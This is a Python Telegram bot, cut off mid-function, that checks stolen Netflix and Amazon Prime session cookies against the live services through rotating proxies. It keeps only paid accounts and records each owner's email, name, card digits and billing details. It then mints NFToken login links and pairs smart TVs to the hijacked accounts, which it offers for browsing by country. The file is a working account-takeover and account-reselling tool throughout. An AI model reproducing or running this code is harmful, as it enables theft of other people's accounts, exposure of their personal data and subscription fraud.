#!/usr/bin/env python3
"""
Unified Prime + Netflix Webhook Bot (Render Singapore)
- Webhook mode via python-telegram-bot Application.run_webhook()
- Auto-registers commands: /start, /ping, /primeaccounts, /nfaccounts, /primetv, /nftv, /clearfree
- Country -> Account -> Details with Back/Next pagination
- Paid-only NF store (Mobile, Standard With Ads, Standard, Premium) + Paid-only Prime store
- Auto-generates & refreshes expired NFToken on account selection (Mobile / PC / TV login links)
- Threaded 1-by-1 queue supporting direct .txt/.cookie/.json, .zip, and .rar
"""

import asyncio
import html
import json
import os
import random
import re
import shutil
import sqlite3
import subprocess
import tempfile
import threading
import time
import urllib.parse
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urljoin, urlparse

import requests
import urllib3
from telegram import (
    BotCommand,
    CallbackQuery,
    Document,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ---------------------------------------------------------------------------
# Configuration (Render Singapore Persistent Disk + Webhook)
# ---------------------------------------------------------------------------
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
WEBHOOK_URL = os.getenv("WEBHOOK_URL", "").strip().rstrip("/")
WEBHOOK_PATH = os.getenv("WEBHOOK_PATH", "webhook").strip("/")
WEBHOOK_SECRET = os.getenv("WEBHOOK_SECRET", "").strip()
PORT = int(os.getenv("PORT", "10000"))

RENDER_DISK_PATH = Path(os.getenv("RENDER_DISK_PATH", "/var/data/media_bot"))
PROXY_FILE = Path(os.getenv("PROXY_FILE", str(RENDER_DISK_PATH / "proxy.txt")))
WORKER_THREADS = int(os.getenv("WORKER_THREADS", "8"))
REQUEST_TIMEOUT = int(os.getenv("REQUEST_TIMEOUT", "20"))
ALLOWED_USER_IDS = {
    int(x.strip())
    for x in os.getenv("ALLOWED_USER_IDS", "").split(",")
    if x.strip().isdigit()
}

PRIME_DIR = RENDER_DISK_PATH / "prime"
NF_DIR = RENDER_DISK_PATH / "netflix"
UPLOAD_DIR = RENDER_DISK_PATH / "uploads"
EXTRACT_DIR = RENDER_DISK_PATH / "extracted"
DB_PATH = RENDER_DISK_PATH / "media_store.db"

COOKIE_EXTS = {".txt", ".cookie", ".json"}
SESSION_KEYS_PRIME = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")
ALL_NF_COOKIE_NAMES = {"NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent"}
CANONICAL_NF_NAMES = {k.lower(): k for k in ALL_NF_COOKIE_NAMES}

ALLOWED_NF_BUCKETS = {"mobile", "standard_with_ads", "standard", "premium"}
NF_BUCKET_LABELS = {
    "mobile": "Mobile",
    "standard_with_ads": "Standard With Ads",
    "standard": "Standard",
    "premium": "Premium",
}

BOT_COMMANDS = [
    BotCommand("start", "Singapore storage & webhook status"),
    BotCommand("ping", "Measure & store Singapore ping"),
    BotCommand("primeaccounts", "Browse paid Prime accounts"),
    BotCommand("nfaccounts", "Browse paid Netflix accounts"),
    BotCommand("primetv", "Activate Prime TV: /primetv CODE6"),
    BotCommand("nftv", "Activate Netflix TV: /nftv CODE8"),
    BotCommand("clearfree", "Purge non-paid NF records"),
]

AMZ_CBL_URL = "https://www.amazon.com/a/code"
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/128.0.0.0 Safari/537.36"
)
DEF_HDRS = {
    "User-Agent": USER_AGENT,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.client.type": "argo",
    "accept-language": "en-US;q=1",
}

TV_ERROR_RE = re.compile(
    r"(that code wasn'?t right|code (is )?(incorrect|invalid|wrong)|try again|"
    r"c[oó]digo (no es |incorrecto|inv[aá]lido)|int[ée]ntalo de nuevo|"
    r"tente novamente|r[ée]essayez|ung[uü]ltig|riprova|kod (yanlış|ge[çc]ersiz))",
    re.I,
)
TV_SUCCESS_RE = re.compile(
    r"(/tv/out/success|your tv is ready|tu tv est[aá] lista|sua tv est[aá] pronta|"
    r"votre t[ée]l[ée] est pr[eê]t|dein tv ist bereit|la tua tv [eè] pronta)",
    re.I,
)


def ensure_dirs() -> None:
    for p in (RENDER_DISK_PATH, PRIME_DIR, NF_DIR, UPLOAD_DIR, EXTRACT_DIR):
        p.mkdir(parents=True, exist_ok=True)
    for bucket in ALLOWED_NF_BUCKETS:
        (NF_DIR / bucket).mkdir(parents=True, exist_ok=True)


def build_webhook_endpoint() -> str:
    if not WEBHOOK_URL:
        return ""
    if WEBHOOK_URL.endswith(f"/{WEBHOOK_PATH}"):
        return WEBHOOK_URL
    return urljoin(f"{WEBHOOK_URL}/", WEBHOOK_PATH)


# ---------------------------------------------------------------------------
# SQLite Storage Layer
# ---------------------------------------------------------------------------
class MediaStore:
    def __init__(self, db_path: Path) -> None:
        self.db_path = db_path
        self._lock = threading.Lock()
        self._init_db()

    def _conn(self) -> sqlite3.Connection:
        c = sqlite3.connect(str(self.db_path), check_same_thread=False)
        c.row_factory = sqlite3.Row
        return c

    def _init_db(self) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS prime_accounts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    account_key TEXT UNIQUE NOT NULL,
                    user_name TEXT NOT NULL,
                    country TEXT NOT NULL,
                    plan TEXT NOT NULL,
                    expiry TEXT,
                    payment_method TEXT,
                    subscription_id TEXT,
                    profiles TEXT,
                    raw_cookie TEXT NOT NULL,
                    updated_at TEXT NOT NULL
                )
                """
            )
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS nf_accounts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    account_key TEXT UNIQUE NOT NULL,
                    user_name TEXT NOT NULL,
                    email TEXT NOT NULL,
                    country TEXT NOT NULL,
                    plan_bucket TEXT NOT NULL,
                    plan_label TEXT NOT NULL,
                    price TEXT,
                    quality TEXT,
                    streams TEXT,
                    member_since TEXT,
                    next_billing TEXT,
                    profiles TEXT,
                    nftoken TEXT,
                    nftoken_expires_utc TEXT,
                    nftoken_expires_unix INTEGER DEFAULT 0,
                    raw_cookie TEXT NOT NULL,
                    updated_at TEXT NOT NULL
                )
                """
            )
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS ping_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    region TEXT NOT NULL,
                    target TEXT NOT NULL,
                    latency_ms REAL,
                    status_code INTEGER,
                    ok INTEGER NOT NULL,
                    checked_at TEXT NOT NULL
                )
                """
            )
            c.commit()

    def upsert_prime(self, rec: Dict[str, Any]) -> int:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO prime_accounts (
                    account_key, user_name, country, plan, expiry,
                    payment_method, subscription_id, profiles, raw_cookie, updated_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT(account_key) DO UPDATE SET
                    user_name=excluded.user_name,
                    country=excluded.country,
                    plan=excluded.plan,
                    expiry=excluded.expiry,
                    payment_method=excluded.payment_method,
                    subscription_id=excluded.subscription_id,
                    profiles=excluded.profiles,
                    raw_cookie=excluded.raw_cookie,
                    updated_at=excluded.updated_at
                """,
                (
                    rec["account_key"],
                    rec["user_name"],
                    rec["country"],
                    rec["plan"],
                    rec.get("expiry") or "Active",
                    rec.get("payment_method") or "N/A",
                    rec.get("subscription_id") or "N/A",
                    rec.get("profiles") or "N/A",
                    rec["raw_cookie"],
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()
            row = c.execute(
                "SELECT id FROM prime_accounts WHERE account_key = ?", (rec["account_key"],)
            ).fetchone()
            return int(row["id"])

    def upsert_nf(self, rec: Dict[str, Any]) -> int:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO nf_accounts (
                    account_key, user_name, email, country, plan_bucket, plan_label,
                    price, quality, streams, member_since, next_billing, profiles,
                    nftoken, nftoken_expires_utc, nftoken_expires_unix, raw_cookie, updated_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT(account_key) DO UPDATE SET
                    user_name=excluded.user_name,
                    email=excluded.email,
                    country=excluded.country,
                    plan_bucket=excluded.plan_bucket,
                    plan_label=excluded.plan_label,
                    price=excluded.price,
                    quality=excluded.quality,
                    streams=excluded.streams,
                    member_since=excluded.member_since,
                    next_billing=excluded.next_billing,
                    profiles=excluded.profiles,
                    nftoken=excluded.nftoken,
                    nftoken_expires_utc=excluded.nftoken_expires_utc,
                    nftoken_expires_unix=excluded.nftoken_expires_unix,
                    raw_cookie=excluded.raw_cookie,
                    updated_at=excluded.updated_at
                """,
                (
                    rec["account_key"],
                    rec["user_name"],
                    rec["email"],
                    rec["country"],
                    rec["plan_bucket"],
                    rec["plan_label"],
                    rec.get("price") or "N/A",
                    rec.get("quality") or "N/A",
                    rec.get("streams") or "N/A",
                    rec.get("member_since") or "N/A",
                    rec.get("next_billing") or "N/A",
                    rec.get("profiles") or "N/A",
                    rec.get("nftoken") or "",
                    rec.get("nftoken_expires_utc") or "",
                    int(rec.get("nftoken_expires_unix") or 0),
                    rec["raw_cookie"],
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()
            row = c.execute(
                "SELECT id FROM nf_accounts WHERE account_key = ?", (rec["account_key"],)
            ).fetchone()
            return int(row["id"])

    def update_nf_token(self, acc_id: int, token: str, expires_utc: str, expires_unix: int) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                UPDATE nf_accounts
                SET nftoken = ?, nftoken_expires_utc = ?, nftoken_expires_unix = ?, updated_at = ?
                WHERE id = ?
                """,
                (token, expires_utc, expires_unix, datetime.now(timezone.utc).isoformat(), acc_id),
            )
            c.commit()

    def purge_non_paid_nf(self) -> int:
        placeholders = ",".join("?" for _ in ALLOWED_NF_BUCKETS)
        with self._lock, self._conn() as c:
            cur = c.execute(
                f"DELETE FROM nf_accounts WHERE plan_bucket NOT IN ({placeholders})",
                tuple(ALLOWED_NF_BUCKETS),
            )
            c.commit()
            return cur.rowcount

    def list_countries(self, table: str) -> List[Tuple[str, int]]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            rows = c.execute(
                f"SELECT country, COUNT(*) AS cnt FROM {t} GROUP BY country ORDER BY cnt DESC, country ASC"
            ).fetchall()
            return [(r["country"], int(r["cnt"])) for r in rows]

    def list_accounts_by_country(self, table: str, country: str) -> List[sqlite3.Row]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            return c.execute(
                f"SELECT * FROM {t} WHERE country = ? ORDER BY id DESC", (country,)
            ).fetchall()

    def get_account(self, table: str, acc_id: int) -> Optional[sqlite3.Row]:
        t = "prime_accounts" if table == "prime" else "nf_accounts"
        with self._conn() as c:
            return c.execute(f"SELECT * FROM {t} WHERE id = ?", (acc_id,)).fetchone()

    def list_all_prime(self) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute("SELECT * FROM prime_accounts ORDER BY id DESC").fetchall()

    def list_all_nf(self) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute("SELECT * FROM nf_accounts ORDER BY id DESC").fetchall()

    def log_ping(self, target: str, ms: Optional[float], code: int, ok: bool) -> None:
        with self._lock, self._conn() as c:
            c.execute(
                """
                INSERT INTO ping_logs (region, target, latency_ms, status_code, ok, checked_at)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                ("render-singapore", target, ms, code, 1 if ok else 0, datetime.now(timezone.utc).isoformat()),
            )
            c.commit()

    def latest_pings(self, limit: int = 3) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute("SELECT * FROM ping_logs ORDER BY id DESC LIMIT ?", (limit,)).fetchall()


# ---------------------------------------------------------------------------
# Proxy, Archive & Cookie Helpers
# ---------------------------------------------------------------------------
def load_proxies() -> List[Dict[str, str]]:
    if not PROXY_FILE.exists():
        return []
    proxies = []
    for raw in PROXY_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        m = re.match(
            r"^(?P<scheme>https?|socks5h?|socks4a?)://"
            r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
            r"(?P<host>[^:\s]+):(?P<port>\d+)$",
            line,
            re.I,
        )
        if m:
            d = m.groupdict()
            u = (
                f"{d['scheme']}://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
                if d.get("user")
                else f"{d['scheme']}://{d['host']}:{d['port']}"
            )
            proxies.append({"http": u, "https": u})
    return proxies


def sanitize_name(s: str) -> str:
    return re.sub(r"[^\w\-. ]", "_", s or "unknown").strip() or "unknown"


def extract_archive_files(archive_path: Path, dest_dir: Path) -> List[Path]:
    dest_dir.mkdir(parents=True, exist_ok=True)
    ext = archive_path.suffix.lower()
    if ext == ".zip":
        with zipfile.ZipFile(archive_path, "r") as zf:
            for member in zf.infolist():
                if member.is_dir():
                    continue
                target = (dest_dir / member.filename).resolve()
                if not str(target).startswith(str(dest_dir.resolve())):
                    continue
                target.parent.mkdir(parents=True, exist_ok=True)
                with zf.open(member) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst)
    elif ext == ".rar":
        ok = False
        for cmd in (
            ["unar", "-o", str(dest_dir), "-f", str(archive_path)],
            ["bsdtar", "-xf", str(archive_path), "-C", str(dest_dir)],
            ["unrar", "x", "-o+", str(archive_path), str(dest_dir)],
        ):
            if shutil.which(cmd[0]):
                r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                if r.returncode == 0:
                    ok = True
                    break
        if not ok:
            raise RuntimeError("No RAR extractor available in container.")
    else:
        raise ValueError(f"Unsupported extension: {ext}")

    out: List[Path] = []
    for root, _, names in os.walk(dest_dir):
        for fn in sorted(names):
            fp = Path(root) / fn
            if fp.suffix.lower() in COOKIE_EXTS:
                out.append(fp)
    return out


def normalize_to_netscape(raw: str) -> str:
    s = (raw or "").strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr = json.loads(s)
            lines = ["# Netscape HTTP Cookie File"]
            for c in arr:
                dom = c.get("domain", ".amazon.com")
                lines.append(
                    f"{dom}\tTRUE\t{c.get('path','/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t"
                    f"{int(c.get('expirationDate', 0))}\t{c.get('name','')}\t{c.get('value','')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    return s


def parse_netscape_dict(raw: str) -> Dict[str, str]:
    jar: Dict[str, str] = {}
    s = (raw or "").strip()
    if not s:
        return jar
    if s.startswith("[") or s.startswith("{"):
        try:
            data = json.loads(s)
            items = data.get("cookies") or data.get("items") if isinstance(data, dict) else data
            if isinstance(items, list):
                for item in items:
                    if isinstance(item, dict):
                        name = CANONICAL_NF_NAMES.get(str(item.get("name", "")).lower(), str(item.get("name", "")))
                        if item.get("value"):
                            jar[name] = str(item["value"]).strip()
        except Exception:
            pass
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        parts = line.split("\t") if "\t" in line else re.split(r"\s+", line, maxsplit=6)
        if len(parts) >= 7 and parts[5].strip():
            name = CANONICAL_NF_NAMES.get(parts[5].strip().lower(), parts[5].strip())
            jar[name] = parts[6].strip().strip('"')
    for m in re.finditer(
        r"(NetflixId|SecureNetflixId|nfvdid|OptanonConsent)\s*(?:=|:)\s*\"?([^;\"'\s]+)\"?",
        s,
        re.I,
    ):
        name = CANONICAL_NF_NAMES.get(m.group(1).lower(), m.group(1))
        jar.setdefault(name, m.group(2).strip())
    return jar


def is_netflix_cookie_blob(raw: str) -> bool:
    lowered = (raw or "").lower()
    return "netflixid" in lowered or ".netflix.com" in lowered


# ---------------------------------------------------------------------------
# NFToken Generation, Links & Refresh
# ---------------------------------------------------------------------------
def _extract_token_from_payload(payload: Any) -> Tuple[Optional[str], Optional[int]]:
    if not isinstance(payload, dict):
        return None, None
    tok_obj = (
        (((payload.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
        or {}
    )
    if isinstance(tok_obj, dict):
        token = tok_obj.get("token") or tok_obj.get("value")
        exp = tok_obj.get("expires") or tok_obj.get("expiresAt")
        if token:
            return str(token).strip(), exp
    raw = json.dumps(payload)
    m = re.search(r'"token"\s*:\s*"([^"]{12,})"', raw)
    if m:
        exp_m = re.search(r'"expires"\s*:\s*(\d{10,13})', raw)
        return m.group(1).strip(), int(exp_m.group(1)) if exp_m else None
    return None, None


def build_nftoken_links(token: str) -> Dict[str, str]:
    enc = urllib.parse.quote(token.strip(), safe="")
    return {
        "mobile": f"https://www.netflix.com/unsupported?nftoken={enc}",
        "pc": f"https://www.netflix.com/login?nftoken={enc}",
        "tv": f"https://www.netflix.com/tv8?nftoken={enc}",
    }


def generate_nftoken_sync(
    raw_cookie: str, proxy: Optional[Dict[str, str]] = None, attempts: int = 3
) -> Dict[str, Any]:
    jar = parse_netscape_dict(raw_cookie)
    netflix_id = jar.get("NetflixId", "")
    if not netflix_id:
        return {"ok": False, "error": "Missing NetflixId"}

    cookie_parts = [f"NetflixId={netflix_id}"]
    if jar.get("SecureNetflixId"):
        cookie_parts.append(f"SecureNetflixId={jar['SecureNetflixId']}")
    headers = {**NFTOKEN_HEADERS, "Cookie": "; ".join(cookie_parts)}

    last_err = "NFToken API error"
    for _ in range(max(1, attempts)):
        try:
            r = requests.get(
                NFTOKEN_API_URL,
                params=NFTOKEN_QUERY_PARAMS,
                headers=headers,
                proxies=proxy,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if r.status_code != 200:
                last_err = f"HTTP {r.status_code}"
                continue
            token, exp = _extract_token_from_payload(r.json())
            if not token:
                last_err = "Token missing in response"
                continue
            now_ts = int(time.time())
            exp_unix = now_ts + 3600
            if isinstance(exp, (int, float)) and exp > 0:
                ts = int(exp)
                if len(str(abs(ts))) == 13:
                    ts //= 1000
                if ts > now_ts:
                    exp_unix = ts
            exp_utc = datetime.fromtimestamp(exp_unix, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
            links = build_nftoken_links(token)
            return {
                "ok": True,
                "token": token,
                "expires_utc": exp_utc,
                "expires_unix": exp_unix,
                **links,
            }
        except Exception as ex:
            last_err = str(ex)
            time.sleep(0.5)
    return {"ok": False, "error": last_err}


def is_token_valid(token: Optional[str], expires_unix: Optional[int]) -> bool:
    if not token or len(token.strip()) < 8:
        return False
    return bool(expires_unix and int(expires_unix) > int(time.time()) + 60)


def resolve_nf_token_info(
    store: MediaStore, row: sqlite3.Row, proxies: List[Dict[str, str]], force: bool = False
) -> Dict[str, Any]:
    cached_tok = (row["nftoken"] or "").strip()
    cached_exp = int(row["nftoken_expires_unix"] or 0)
    if not force and is_token_valid(cached_tok, cached_exp):
        return {
            "ok": True,
            "token": cached_tok,
            "expires_utc": row["nftoken_expires_utc"] or "",
            "expires_unix": cached_exp,
            **build_nftoken_links(cached_tok),
        }

    proxy = random.choice(proxies) if proxies else None
    fresh = generate_nftoken_sync(row["raw_cookie"], proxy=proxy, attempts=3)
    if fresh.get("ok"):
        store.update_nf_token(
            int(row["id"]),
            fresh["token"],
            fresh["expires_utc"],
            int(fresh["expires_unix"]),
        )
    return fresh


# ---------------------------------------------------------------------------
# Prime & Netflix Checkers (Paid-Only)
# ---------------------------------------------------------------------------
def check_prime_sync(path: Path, proxies: List[Dict[str, str]]) -> Dict[str, Any]:
    raw = normalize_to_netscape(path.read_text(encoding="utf-8", errors="ignore"))
    jar = parse_netscape_dict(raw)
    if not any(k in jar for k in SESSION_KEYS_PRIME):
        return {"status": "BAD", "file": path.name, "error": "No session"}
    proxy = random.choice(proxies) if proxies else None
    ck_hdr = "; ".join(f"{k}={v}" for k, v in jar.items())
    try:
        r = requests.get(
            AMZ_CBL_URL,
            headers={**DEF_HDRS, "Cookie": ck_hdr},
            proxies=proxy,
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        if not (r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text)):
            return {"status": "BAD", "file": path.name, "error": f"HTTP {r.status_code}"}
        pv = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_HDRS, "Cookie": ck_hdr},
            proxies=proxy,
            allow_redirects=True,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        txt = pv.text if pv.status_code == 200 else ""
        sub_m = re.search(r"subscriptionId=([A-Z0-9]+)", txt)
        card_m = re.search(
            r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"', txt
        )
        if not (sub_m or card_m):
            return {"status": "FREE_DROPPED", "file": path.name}
        c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', txt)
        nm_m = re.search(r'"customerName":\s*"([^"]+)"', txt)
        profs = re.findall(r'"profileName":\s*"([^"]+)"', txt)
        user = nm_m.group(1).strip() if nm_m else path.stem
        country = (c_m.group(1) if c_m else "US").upper()
        key = f"{user.lower()}_{country}_{jar.get('session-token', jar.get('at-main', path.name))[:16]}"
        hit_file = PRIME_DIR / f"{sanitize_name(user)}-{country}-PAID.txt"
        hit_file.write_text(raw, encoding="utf-8")
        return {
            "status": "HIT",
            "account_key": key,
            "user_name": user,
            "country": country,
            "plan": "Amazon Prime",
            "expiry": "Active",
            "payment_method": f"Card •••• {card_m.group(2)}" if card_m else "Subscribed",
            "subscription_id": sub_m.group(1) if sub_m else "N/A",
            "profiles": ", ".join(dict.fromkeys(profs)) if profs else "Default",
            "raw_cookie": raw,
        }
    except Exception as ex:
        return {"status": "BAD", "file": path.name, "error": str(ex)}


def classify_nf_bucket(raw_plan: str, quality: str, streams: str) -> Optional[Tuple[str, str]]:
    norm = re.sub(r"[^\w]+", "_", (raw_plan or "").lower()).strip("_")
    q = (quality or "").lower()
    if any(k in norm for k in ("free", "trial", "cancel", "hold", "expired", "none")):
        return None
    if "premium" in norm or "4k" in q or "uhd" in q:
        return "premium", NF_BUCKET_LABELS["premium"]
    if "ads" in norm or "adverts" in norm or "pub" in norm:
        return "standard_with_ads", NF_BUCKET_LABELS["standard_with_ads"]
    if "standard" in norm or "hd" in q:
        return "standard", NF_BUCKET_LABELS["standard"]
    if "mobile" in norm or "ponsel" in norm or streams == "1":
        return "mobile", NF_BUCKET_LABELS["mobile"]
    return None


def check_netflix_sync(path: Path, proxies: List[Dict[str, str]], store: MediaStore) -> Dict[str, Any]:
    raw = normalize_to_netscape(path.read_text(encoding="utf-8", errors="ignore"))
    jar = parse_netscape_dict(raw)
    if not jar.get("NetflixId"):
        return {"status": "BAD", "file": path.name, "error": "Missing NetflixId"}

    proxy = random.choice(proxies) if proxies else None
    sess = requests.Session()
    sess.cookies.update(jar)
    try:
        r = sess.get(
            "https://www.netflix.com/account/membership",
            headers={"User-Agent": USER_AGENT, "Accept-Encoding": "identity"},
            proxies=proxy,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        if r.status_code != 200 or not r.text:
            return {"status": "BAD", "file": path.name, "error": f"HTTP {r.status_code}"}
        txt = r.text
        status_m = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', txt)
        if "current_member" not in (status_m.group(1) if status_m else "").lower():
            return {"status": "FREE_DROPPED", "file": path.name}

        email_m = re.search(r'"emailAddress"\s*:\s*"([^"]+)"', txt)
        name_m = re.search(r'"firstName"\s*:\s*"([^"]+)"', txt)
        country_m = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', txt)
        plan_m = re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', txt)
        price_m = re.search(r'"formattedPlanPrice"\s*:\s*"([^"]+)"', txt)
        qual_m = re.search(r'"videoQuality"\s*:\s*"([^"]+)"', txt)
        str_m = re.search(r'"maxStreams"\s*:\s*"?(\d+)"?', txt)
        since_m = re.search(r'"memberSince"\s*:\s*"([^"]+)"', txt)
        next_m = re.search(r'"nextBillingDate"\s*:\s*"([^"]+)"', txt)
        profs = re.findall(r'"profileName"\s*:\s*"([^"]+)"', txt)

        raw_plan = html.unescape(plan_m.group(1)) if plan_m else ""
        quality = html.unescape(qual_m.group(1)) if qual_m else ""
        streams = str_m.group(1) if str_m else ""
        bucket = classify_nf_bucket(raw_plan, quality, streams)
        if not bucket:
            return {"status": "FREE_DROPPED", "file": path.name}
        plan_bucket, plan_label = bucket

        email = html.unescape(email_m.group(1)) if email_m else path.stem
        user = html.unescape(name_m.group(1)) if name_m else email.split("@")[0]
        country = (country_m.group(1) if country_m else "XX").upper()
        key = f"{email.lower()}_{country}"

        tok_info = generate_nftoken_sync(raw, proxy=proxy, attempts=2)
        tok_str = tok_info["token"] if tok_info.get("ok") else ""
        tok_exp_utc = tok_info["expires_utc"] if tok_info.get("ok") else ""
        tok_exp_unix = int(tok_info["expires_unix"]) if tok_info.get("ok") else 0

        hit_file = NF_DIR / plan_bucket / f"{country}_{sanitize_name(email)}.txt"
        hit_file.write_text(raw, encoding="utf-8")

        rec = {
            "account_key": key,
            "user_name": user,
            "email": email,
            "country": country,
            "plan_bucket": plan_bucket,
            "plan_label": plan_label,
            "price": html.unescape(price_m.group(1)) if price_m else "N/A",
            "quality": quality or "N/A",
            "streams": streams or "N/A",
            "member_since": html.unescape(since_m.group(1)) if since_m else "N/A",
            "next_billing": html.unescape(next_m.group(1)) if next_m else "N/A",
            "profiles": ", ".join(dict.fromkeys(profs)) if profs else "Default",
            "nftoken": tok_str,
            "nftoken_expires_utc": tok_exp_utc,
            "nftoken_expires_unix": tok_exp_unix,
            "raw_cookie": raw,
        }
        acc_id = store.upsert_nf(rec)
        return {"status": "HIT", "id": acc_id, **rec}
    except Exception as ex:
        return {"status": "BAD", "file": path.name, "error": str(ex)}


def pair_prime_tv_sync(raw_cookie: str, tv_code: str, proxy: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "Prime TV code must be 6 alphanumeric chars."}
    jar = parse_netscape_dict(raw_cookie)
    ck_hdr = "; ".join(f"{k}={v}" for k, v in jar.items())
    s = requests.Session()
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}
    r = s.get(AMZ_CBL_URL, headers=hdrs, proxies=proxy, allow_redirects=False, timeout=REQUEST_TIMEOUT, verify=False)
    if r.status_code != 200:
        return {"success": False, "error": f"HTTP {r.status_code}"}
    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "CSRF token not found"}
    pr = s.post(
        AMZ_CBL_URL,
        data={"csrfToken": csrf_m.group(1), "cbl-code": code, "language": "en_US"},
        headers={**hdrs, "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.amazon.com"},
        proxies=proxy,
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
        verify=False,
    )
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    return {"success": False, "error": st or loc or "Activation failed"}


def pair_nf_tv_sync(raw_cookie: str, tv_code: str, proxy: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
    code = re.sub(r"\D", "", tv_code or "")
    if len(code) != 8:
        return {"success": False, "error": "Netflix TV code must be 8 digits."}
    jar = parse_netscape_dict(raw_cookie)
    if not jar.get("NetflixId"):
        return {"success": False, "error": "Missing NetflixId"}
    s = requests.Session()
    s.cookies.update(jar)
    url = "https://www.netflix.com/tv8"
    hdrs = {"User-Agent": USER_AGENT, "Accept-Language": "en-US,en;q=0.5"}
    r = s.get(url, headers=hdrs, proxies=proxy, timeout=REQUEST_TIMEOUT, verify=False)
    if r.status_code != 200:
        return {"success": False, "error": f"GET /tv8 HTTP {r.status_code}"}
    m = re.search(r'(?:name="authURL"\s+value="([^"]+)"|c1\.[a-zA-Z0-9%+=/]+)', r.text)
    if not m:
        return {"success": False, "error": "authURL missing"}
    auth_url = urllib.parse.unquote(m.group(1) or m.group(0))
